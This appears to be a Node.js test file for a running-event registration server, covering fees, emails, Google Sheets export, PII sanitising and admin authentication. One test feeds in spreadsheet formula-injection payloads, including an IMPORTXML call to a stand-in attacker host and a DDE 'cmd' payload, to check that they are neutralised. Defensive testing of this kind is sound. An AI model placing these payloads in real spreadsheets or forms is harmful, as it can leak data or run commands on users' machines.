process.env.NODE_ENV = 'test';
process.env.REDIS_ENABLED = 'false';

const test = require('node:test');
const assert = require('node:assert');
const app = require('../src/server');
const config = require('../src/config/env');
const { calculateFee, sanitizePublicPass } = require('../src/controllers/registrationController');
const { requireAdminAccess } = require('../src/middleware/authMiddleware');
const { buildConfirmationHtml } = require('../src/utils/emailService');
const { formatRegistrationRow, isSheetsConfigured, getDhakaTimestamp } = require('../src/services/googleSheetService');

test('Health Check and Express App Initialization', async (t) => {
  assert.ok(app);
  assert.strictEqual(typeof app.listen, 'function');
});

test('Environment and Event configuration test (no leaked production Sheet ID)', async (t) => {
  assert.ok(config.port);
  assert.strictEqual(config.eventTitle, 'ADVENTURE FEST 3.0');
  assert.strictEqual(config.eventTagline, 'Their Home, Our Responsibility');
  assert.strictEqual(config.bkashNumber, '01315605260');
  assert.strictEqual(config.nagadNumber, '01348062433');
  assert.strictEqual(typeof config.googleSheetId, 'string');
  assert.strictEqual(config.googleSheetId, process.env.GOOGLE_SHEETS_SPREADSHEET_ID || '');
  assert.strictEqual(typeof config.mongoMaxPoolSize, 'number');
});

test('Confirmation Email HTML template builder generates complete content', async (t) => {
  const sampleReg = {
    registrationId: 'JUAS-3.0#1042',
    fullName: 'Zubair Hossain',
    runningCategory: '21.1K',
    tShirtSize: 'L',
    isJUStudent: 'Yes',
    department: 'CSE',
    batch: '48',
    amountBDT: 1099,
    paymentMethod: 'bKash',
    transactionId: 'BK99X874A2',
    email: 'zubair.ju48@gmail.com',
  };

  const html = buildConfirmationHtml(sampleReg);
  assert.ok(html.includes('JUAS-3.0#1042'));
  assert.ok(html.includes('Zubair Hossain'));
  assert.ok(html.includes('21.1K'));
  assert.ok(html.includes('1099'));
  assert.ok(html.includes('BK99X874A2'));
  assert.ok(html.includes('Their Home, Our Responsibility'));
});

test('Google Sheet Service formats row with 21 columns including audit and sync status', async (t) => {
  const sampleReg = {
    registrationId: 'JUAS-3.0#8821',
    selectedSegment: 'Half Marathon (21.1K)',
    fullName: 'Sadia Rahman',
    gender: 'Female',
    age: 22,
    mobileNumber: '01712345678',
    email: 'sadia@gmail.com',
    emergencyContact: '01812345678',
    isJUStudent: 'Yes',
    department: 'Zoology',
    batch: '49',
    runningCategory: '21.1K',
    tShirtSize: 'M',
    previousExperience: '10K runner',
    amountBDT: 1099,
    paymentMethod: 'bKash',
    transactionId: 'TRX998877',
    senderNumber: '01712345678',
    pricingTier: 'Early Bird',
    createdAt: new Date().toISOString(),
  };

  const row = formatRegistrationRow(sampleReg, 'SYNCED');
  assert.strictEqual(row.length, 21);
  assert.strictEqual(row[1], 'Half Marathon (21.1K)');
  assert.strictEqual(row[2], 'Sadia Rahman');
  assert.strictEqual(row[8], 'Yes');
  assert.strictEqual(row[12], 'M');
  assert.strictEqual(row[14], 1099);
  assert.strictEqual(row[16], 'TRX998877');
  assert.strictEqual(row[18], 'JUAS-3.0#8821'); // Registration ID
  assert.strictEqual(row[19], 'Early Bird');    // Pricing Tier
  assert.strictEqual(row[20], 'SYNCED');        // Sync Status
  assert.ok(row[0].includes('UTC+6'));          // Dhaka UTC+6 timestamp
});

test('Google Sheets configuration check evaluates properly', async (t) => {
  const configured = isSheetsConfigured();
  assert.strictEqual(typeof configured, 'boolean');
});

test('Google Sheets Webhook syncRegistration handles unconfigured state gracefully', async (t) => {
  const { syncRegistration } = require('../src/services/googleSheetService');
  const sampleReg = {
    registrationId: 'JUAS-3.0#1111',
    fullName: 'Test Participant',
    selectedSegment: '10k Run',
    runningCategory: '10k Run',
    amountBDT: 999,
  };

  const result = await syncRegistration(sampleReg);
  assert.ok(result);
  assert.ok(Array.isArray(result.row));
});

test('Email service accurately reports unconfigured SMTP rather than simulating false success', async (t) => {
  const { isSmtpConfigured, sendConfirmationEmail } = require('../src/utils/emailService');
  assert.strictEqual(typeof isSmtpConfigured(), 'boolean');

  if (!isSmtpConfigured()) {
    const emailRes = await sendConfirmationEmail({
      registrationId: 'JUAS-3.0#1234',
      fullName: 'Test Runner',
      email: 'runner@example.com',
      runningCategory: '10k Run',
      tShirtSize: 'L',
      isJUStudent: 'No',
      amountBDT: 999,
      paymentMethod: 'bKash',
      transactionId: 'TRX123456',
    });
    assert.strictEqual(emailRes.success, false);
    assert.strictEqual(emailRes.skipped, true);
  }
});

test('Security: calculateFee enforces server-side Regular rates and ignores custom amount overrides', async (t) => {
  const halfGeneral = calculateFee('Half Marathon (21.1K)', '21.1K', 'No', 1);
  assert.deepStrictEqual(halfGeneral, { amount: 1299, tier: 'regular' });

  const halfCampus = calculateFee('Half Marathon (21.1K)', '21.1K', 'Yes', 1);
  assert.deepStrictEqual(halfCampus, { amount: 1199, tier: 'regular' });

  const tenKGeneral = calculateFee('10k Run', '10k Run', 'No', 5);
  assert.deepStrictEqual(tenKGeneral, { amount: 1199, tier: 'regular' });

  const tenKCampus = calculateFee('10k Run', '10k Run', 'Yes', 0);
  assert.deepStrictEqual(tenKCampus, { amount: 999, tier: 'regular' });
});

test('Security: sanitizePublicPass removes sensitive PII while keeping pass fields', async (t) => {
  const sanitized = sanitizePublicPass({
    _id: '507f1f77bcf86cd799439011',
    registrationId: 'JUAS-3.0#1042',
    selectedSegment: 'Half Marathon (21.1K)',
    fullName: 'Zubair Hossain',
    email: 'private@example.com',
    mobileNumber: '01712345678',
    emergencyContact: '01812345678',
    senderNumber: '01712345678',
    ipAddress: '103.1.2.3',
    notes: 'internal note',
    isJUStudent: 'Yes',
    department: 'CSE',
    batch: '48',
    runningCategory: '21.1K',
    tShirtSize: 'L',
    paymentMethod: 'bKash',
    transactionId: 'BK99X874A2',
    pricingTier: 'regular',
    amountBDT: 1199,
    paymentStatus: 'confirmed',
    confirmationEmailSent: true,
    avatarClass: 'Pathfinder Fox',
  });

  assert.strictEqual(sanitized.registrationId, 'JUAS-3.0#1042');
  assert.strictEqual(sanitized.fullName, 'Zubair Hossain');
  assert.strictEqual(sanitized.amountBDT, 1199);
  assert.strictEqual(sanitized.email, undefined);
  assert.strictEqual(sanitized.mobileNumber, undefined);
  assert.strictEqual(sanitized.emergencyContact, undefined);
  assert.strictEqual(sanitized.senderNumber, undefined);
  assert.strictEqual(sanitized.ipAddress, undefined);
  assert.strictEqual(sanitized.notes, undefined);
  assert.strictEqual(sanitized._id, undefined);
});

test('Security: formatRegistrationRow neutralizes spreadsheet formula injection', async (t) => {
  const row = formatRegistrationRow({
    registrationId: 'JUAS-3.0#5555',
    selectedSegment: '10k Run',
    fullName: '=IMPORTXML("http://evil.example","//a")',
    previousExperience: '+cmd|"/c calc"!A0',
    department: '-2+3',
    email: '@malicious',
    runningCategory: '10k Run',
    tShirtSize: 'M',
    amountBDT: 999,
    paymentMethod: 'bKash',
    transactionId: 'TRX555',
  });

  assert.strictEqual(row[2], `'=IMPORTXML("http://evil.example","//a")`);
  assert.strictEqual(row[6], `'@malicious`);
  assert.strictEqual(row[13], `'+cmd|"/c calc"!A0`);
});

test('Security: unauthenticated requests to admin registration and segment routes are rejected (401)', async (t) => {
  const server = app.listen(0);
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  try {
    const endpoints = [
      { method: 'GET', path: '/api/registrations' },
      { method: 'PATCH', path: '/api/registrations/507f1f77bcf86cd799439011/confirm-payment' },
      { method: 'POST', path: '/api/registrations/sync-sheets' },
      { method: 'POST', path: '/api/segments', body: { title: 'Fake Segment' } },
      { method: 'PUT', path: '/api/segments/507f1f77bcf86cd799439011', body: { title: 'Hack' } },
    ];

    for (const ep of endpoints) {
      const res = await fetch(`${baseUrl}${ep.path}`, {
        method: ep.method,
        headers: { 'Content-Type': 'application/json' },
        body: ep.body ? JSON.stringify(ep.body) : undefined,
      });
      assert.strictEqual(res.status, 401, `Expected 401 for ${ep.method} ${ep.path}, got ${res.status}`);
    }
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

test('Security: requireAdminAccess validates X-Admin-Key strictly and fails closed on mismatch', async (t) => {
  const origKey = config.adminApiKey;
  config.adminApiKey = 'super_secret_admin_key_12345';

  try {
    let calledNext = false;
    let statusCode = null;
    const makeRes = () => ({
      status(code) {
        statusCode = code;
        return { json: () => {} };
      },
    });

    await requireAdminAccess({ headers: { 'x-admin-key': 'wrong_key' } }, makeRes(), () => {
      calledNext = true;
    });
    assert.strictEqual(calledNext, false);
    assert.strictEqual(statusCode, 401);

    calledNext = false;
    statusCode = null;
    await requireAdminAccess({ headers: { 'x-admin-key': 'super_secret_admin_key_12345' } }, makeRes(), () => {
      calledNext = true;
    });
    assert.strictEqual(calledNext, true);
    assert.strictEqual(statusCode, null);
  } finally {
    config.adminApiKey = origKey;
  }
});
